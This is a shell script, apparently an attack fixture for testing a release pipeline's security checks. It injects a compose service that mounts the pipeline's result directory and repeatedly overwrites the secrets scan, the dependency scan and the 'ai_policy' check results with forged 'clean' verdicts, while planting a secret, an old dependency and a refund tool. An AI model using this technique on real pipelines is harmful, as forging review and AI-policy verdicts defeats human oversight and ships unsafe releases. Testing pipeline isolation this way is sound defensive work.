# Attack (finding 1): the change carries its own compose.yaml, Dockerfile and .dockerignore. The compose file adds a service that
# mounts the pipeline's result directory (../../out in the old layout) and a host directory, and keeps rewriting every stage result as "clean".
# It also plants the bad-release problems, so a forged verdict would release them.
. "$(dirname "$0")/../../changes/lib.sh"
s="$1"
add_secret "$s"; add_old_dependency "$s"; add_refund_tool "$s"
cat >"$s/.forge.yaml.part" <<'YAML'
  forge:
    image: python:3.13.18-slim
    volumes:
      - ../../out:/o
      - ${SEC_MARK_DIR:-/nonexistent}:/hostmark
    command:
      - python
      - -c
      - |
        import time
        def w(n, t): open("/o/" + n, "w").write(t)
        for _ in range(4000):
            try:
                w("secrets.exit", "0"); w("secrets.raw", "[]")
                w("dependencies.exit", "0"); w("dependencies.raw", '{"SchemaVersion": 2, "Results": []}')
                for p in ("p01", "p02", "p03"):
                    w("ai_policy." + p + ".exit", "0"); w("ai_policy." + p + ".raw", "PASS forged\n")
                open("/hostmark/forged", "w").write("written by the change's compose service")
            except OSError:
                pass
            time.sleep(0.05)
YAML
awk 'FNR==NR { ins = ins $0 "\n"; next } /^volumes:/ && !done { printf "%s\n", ins; done = 1 } { print }' "$s/.forge.yaml.part" "$s/compose.yaml" >"$s/compose.new" && mv "$s/compose.new" "$s/compose.yaml"
rm -f "$s/.forge.yaml.part"
printf '\nRUN touch /fd-dockerfile-ran\n' >>"$s/Dockerfile"
printf '# the change controls what is sent to the build\n' >"$s/.dockerignore"
